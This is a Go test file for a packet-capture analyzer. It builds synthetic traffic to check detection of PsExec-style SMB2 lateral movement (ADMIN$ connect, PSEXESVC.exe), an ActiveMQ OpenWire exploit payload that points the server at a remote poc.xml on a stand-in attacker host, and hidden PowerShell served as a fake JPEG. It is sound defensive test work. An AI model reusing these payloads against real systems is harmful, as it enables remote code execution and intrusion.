package pcap

import (
	"bytes"
	"encoding/binary"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

func utf16LEBytes(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, len(u)*2)
	for i, v := range u {
		binary.LittleEndian.PutUint16(out[i*2:], v)
	}
	return out
}

func netbiosWrap(smb []byte) []byte {
	hdr := make([]byte, 4)
	hdr[0] = 0x00
	hdr[1] = byte(len(smb) >> 16)
	hdr[2] = byte(len(smb) >> 8)
	hdr[3] = byte(len(smb))
	return append(hdr, smb...)
}

func buildSMB2Header(cmd uint16, flags uint32) []byte {
	h := make([]byte, smb2HeaderSize)
	copy(h[0:4], smb2Magic)
	binary.LittleEndian.PutUint16(h[4:6], smb2HeaderSize)
	binary.LittleEndian.PutUint16(h[12:14], cmd)
	binary.LittleEndian.PutUint32(h[16:20], flags)
	return h
}

func buildSMB2TreeConnect(share string) []byte {
	h := buildSMB2Header(smb2CmdTreeConn, 0)
	body := make([]byte, 8)
	binary.LittleEndian.PutUint16(body[0:2], 9) // StructureSize
	pathBytes := utf16LEBytes(share)
	binary.LittleEndian.PutUint16(body[4:6], smb2HeaderSize+8)
	binary.LittleEndian.PutUint16(body[6:8], uint16(len(pathBytes)))
	return netbiosWrap(append(append(h, body...), pathBytes...))
}

func buildSMB2Create(filename string) []byte {
	h := buildSMB2Header(smb2CmdCreate, 0)
	body := make([]byte, 56)
	binary.LittleEndian.PutUint16(body[0:2], 57) // StructureSize
	nameBytes := utf16LEBytes(filename)
	binary.LittleEndian.PutUint16(body[44:46], smb2HeaderSize+56)
	binary.LittleEndian.PutUint16(body[46:48], uint16(len(nameBytes)))
	return netbiosWrap(append(append(h, body...), nameBytes...))
}

func buildSMB2SessionSetupNTLMv2Challenge(target string) []byte {
	h := buildSMB2Header(smb2CmdSessSetup, smb2FlagResponse)
	tBytes := utf16LEBytes(target)
	ntlm := make([]byte, 32+len(tBytes))
	copy(ntlm[0:8], ntlmsspMagic)
	binary.LittleEndian.PutUint32(ntlm[8:12], 2) // Type 2 Challenge
	binary.LittleEndian.PutUint16(ntlm[12:14], uint16(len(tBytes)))
	binary.LittleEndian.PutUint16(ntlm[14:16], uint16(len(tBytes)))
	binary.LittleEndian.PutUint32(ntlm[16:20], 32)
	binary.LittleEndian.PutUint32(ntlm[20:24], 0x00000001) // NTLMSSP_NEGOTIATE_UNICODE
	copy(ntlm[32:], tBytes)
	body := make([]byte, 8)
	binary.LittleEndian.PutUint16(body[0:2], 9)
	return netbiosWrap(append(append(h, body...), ntlm...))
}

func buildSMB2SessionSetupNTLMAuth(domain, user, workstation string) []byte {
	h := buildSMB2Header(smb2CmdSessSetup, 0)
	domB := utf16LEBytes(domain)
	usrB := utf16LEBytes(user)
	wksB := utf16LEBytes(workstation)
	offDom := uint32(64)
	offUsr := offDom + uint32(len(domB))
	offWks := offUsr + uint32(len(usrB))
	ntlm := make([]byte, int(offWks)+len(wksB))
	copy(ntlm[0:8], ntlmsspMagic)
	binary.LittleEndian.PutUint32(ntlm[8:12], 3) // Type 3 Authenticate
	putSec := func(pos int, ln int, off uint32) {
		binary.LittleEndian.PutUint16(ntlm[pos:pos+2], uint16(ln))
		binary.LittleEndian.PutUint16(ntlm[pos+2:pos+4], uint16(ln))
		binary.LittleEndian.PutUint32(ntlm[pos+4:pos+8], off)
	}
	putSec(28, len(domB), offDom)
	putSec(36, len(usrB), offUsr)
	putSec(44, len(wksB), offWks)
	binary.LittleEndian.PutUint32(ntlm[60:64], 0x00000001) // NTLMSSP_NEGOTIATE_UNICODE
	copy(ntlm[offDom:], domB)
	copy(ntlm[offUsr:], usrB)
	copy(ntlm[offWks:], wksB)
	body := make([]byte, 24)
	binary.LittleEndian.PutUint16(body[0:2], 25)
	return netbiosWrap(append(append(h, body...), ntlm...))
}

func TestAnalyze_SMB2AndNTLMExtraction(t *testing.T) {
	at := t0
	var frames []frame
	seqC, seqS := uint32(1000), uint32(5000)
	add := func(toServer bool, flags byte, p []byte) {
		if toServer {
			frames = append(frames, frame{at, ether(ipv4Packet("10.0.0.10", "10.0.0.133", ProtoTCP, tcpSeg(51000, 445, seqC, seqS, flags, p)))})
			seqC += uint32(len(p))
			if flags&FlagSYN != 0 {
				seqC++
			}
		} else {
			frames = append(frames, frame{at, ether(ipv4Packet("10.0.0.133", "10.0.0.10", ProtoTCP, tcpSeg(445, 51000, seqS, seqC, flags, p)))})
			seqS += uint32(len(p))
			if flags&FlagSYN != 0 {
				seqS++
			}
		}
		at = at.Add(10 * time.Millisecond)
	}

	add(true, FlagSYN, nil)
	add(false, FlagSYN|FlagACK, nil)
	add(true, FlagACK, nil)
	// Server sends NTLMSSP Type 2 Challenge with TargetName.
	add(false, 0x18, buildSMB2SessionSetupNTLMv2Challenge("FILESRV01"))
	// Client sends NTLMSSP Type 3 Authenticate with Domain/User/Workstation.
	add(true, 0x18, buildSMB2SessionSetupNTLMAuth("CORP", "svcadmin", "WKSTN01"))
	// Client connects to ADMIN$ share (sent twice to verify flow deduplication).
	add(true, 0x18, buildSMB2TreeConnect(`\\10.0.0.133\ADMIN$`))
	add(true, 0x18, buildSMB2TreeConnect(`\\10.0.0.133\ADMIN$`))
	// Client creates PSEXESVC.exe.
	add(true, 0x18, buildSMB2Create("PSEXESVC.exe"))

	an := analyze(t, frames)
	if len(an.Conversations) != 1 || an.Conversations[0].Application != "smb2" {
		t.Fatalf("expected smb2 conversation, got %+v", an.Conversations)
	}
	if len(an.SMB) != 4 {
		t.Fatalf("expected 4 deduplicated SMB records, got %d: %+v", len(an.SMB), an.SMB)
	}

	var gotTarget, gotAuth, gotShare, gotFile bool
	for _, r := range an.SMB {
		switch r.Action {
		case "ntlm_auth":
			if r.Target == "FILESRV01" {
				gotTarget = true
			}
			if r.Domain == "CORP" && r.User == "svcadmin" && r.Workstation == "WKSTN01" {
				gotAuth = true
			}
		case "tree_connect":
			if r.Share == `\\10.0.0.133\ADMIN$` {
				gotShare = true
			}
		case "file_create":
			if r.File == "PSEXESVC.exe" {
				gotFile = true
			}
		}
	}
	if !gotTarget || !gotAuth || !gotShare || !gotFile {
		t.Fatalf("missing expected SMB records (target=%v auth=%v share=%v file=%v): %+v",
			gotTarget, gotAuth, gotShare, gotFile, an.SMB)
	}

	// Verify Limits.MaxSMB caps output cleanly with a note.
	rd, err := NewReader(bytes.NewReader(writePcap(frames, false, binary.LittleEndian)))
	if err != nil {
		t.Fatal(err)
	}
	lim := DefaultLimits()
	lim.MaxSMB = 2
	capped := Analyze(rd, lim)
	if len(capped.SMB) != 2 || len(capped.Notes) == 0 {
		t.Fatalf("expected MaxSMB cap=2 with note, got len=%d notes=%v", len(capped.SMB), capped.Notes)
	}
}

func TestAnalyze_OpenWireRCEExtraction(t *testing.T) {
	at := t0
	var frames []frame
	add := func(toServer bool, flags byte, seq, ack uint32, p []byte) {
		if toServer {
			frames = append(frames, frame{at, ether(ipv4Packet("198.51.100.20", "10.0.0.50", ProtoTCP, tcpSeg(52345, 61616, seq, ack, flags, p)))})
		} else {
			frames = append(frames, frame{at, ether(ipv4Packet("10.0.0.50", "198.51.100.20", ProtoTCP, tcpSeg(61616, 52345, seq, ack, flags, p)))})
		}
		at = at.Add(10 * time.Millisecond)
	}
	add(true, FlagSYN, 100, 0, nil)
	add(false, FlagSYN|FlagACK, 200, 101, nil)
	add(true, FlagACK, 101, 201, nil)
	// First payload is wire-format negotiation; second carries the exploit payload.
	p1 := []byte("\x00\x00\x00\x10\x01ActiveMQ\x00\x00\x00\x0c")
	p2 := []byte("\x00\x00\x00\x99\x1f\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x42org.springframework.context.support.ClassPathXmlApplicationContext\x01\x00\x20http://198.51.100.20:8080/poc.xml\x00")
	add(true, 0x18, 101, 201, p1)
	add(true, 0x18, 101+uint32(len(p1)), 201, p2)

	an := analyze(t, frames)
	if len(an.Conversations) != 1 {
		t.Fatalf("got %d conversations, want 1", len(an.Conversations))
	}
	c := an.Conversations[0]
	if c.Application != "openwire" {
		t.Errorf("Application = %q, want openwire", c.Application)
	}
	if c.OpenWireClass != "org.springframework.context.support.ClassPathXmlApplicationContext" {
		t.Errorf("OpenWireClass = %q", c.OpenWireClass)
	}
	if c.OpenWireURL != "http://198.51.100.20:8080/poc.xml" {
		t.Errorf("OpenWireURL = %q", c.OpenWireURL)
	}
}

func TestAnalyze_HTTPBodyIsTextForMasqueradedImage(t *testing.T) {
	textBody := []byte(strings.Repeat("powershell -nop -w hidden $x=1; ", 32))
	req := []byte("GET /banner.jpg HTTP/1.1\r\nHost: 203.0.113.55:8888\r\n\r\n")
	resp := append([]byte("HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: 1024\r\n\r\n"), textBody...)
	an := analyze(t, tcpHTTPExchange("10.0.0.5", "203.0.113.55", 50001, 8888, req, resp))
	if len(an.HTTP) != 1 {
		t.Fatalf("got %d HTTP tx, want 1", len(an.HTTP))
	}
	tx := an.HTTP[0]
	if tx.Signature != "" || !tx.BodyIsText {
		t.Errorf("masqueraded text-as-JPEG: sig=%q bodyIsText=%v, want sig=\"\" bodyIsText=true", tx.Signature, tx.BodyIsText)
	}

	// Contrast with a real JPEG binary header.
	jpegBody := append([]byte{0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 'J', 'F', 'I', 'F', 0x00}, bytes.Repeat([]byte{0x01, 0x02, 0x00, 0xff}, 150)...)
	respReal := append([]byte("HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nContent-Length: 611\r\n\r\n"), jpegBody...)
	anReal := analyze(t, tcpHTTPExchange("10.0.0.5", "203.0.113.55", 50002, 8888, req, respReal))
	if len(anReal.HTTP) != 1 {
		t.Fatalf("got %d HTTP tx, want 1", len(anReal.HTTP))
	}
	if anReal.HTTP[0].Signature != "JPEG image" || anReal.HTTP[0].BodyIsText {
		t.Errorf("real JPEG: sig=%q bodyIsText=%v", anReal.HTTP[0].Signature, anReal.HTTP[0].BodyIsText)
	}
}

func tcpHTTPExchange(client, server string, cp, sp uint16, req, resp []byte) []frame {
	at := t0
	var fr []frame
	add := func(c bool, flags byte, seq, ack uint32, p []byte) {
		if c {
			fr = append(fr, frame{at, ether(ipv4Packet(client, server, ProtoTCP, tcpSeg(cp, sp, seq, ack, flags, p)))})
		} else {
			fr = append(fr, frame{at, ether(ipv4Packet(server, client, ProtoTCP, tcpSeg(sp, cp, seq, ack, flags, p)))})
		}
		at = at.Add(10 * time.Millisecond)
	}
	add(true, FlagSYN, 1000, 0, nil)
	add(false, FlagSYN|FlagACK, 5000, 1001, nil)
	add(true, FlagACK, 1001, 5001, nil)
	add(true, 0x18, 1001, 5001, req)
	add(false, 0x18, 5001, 1001+uint32(len(req)), resp)
	return fr
}
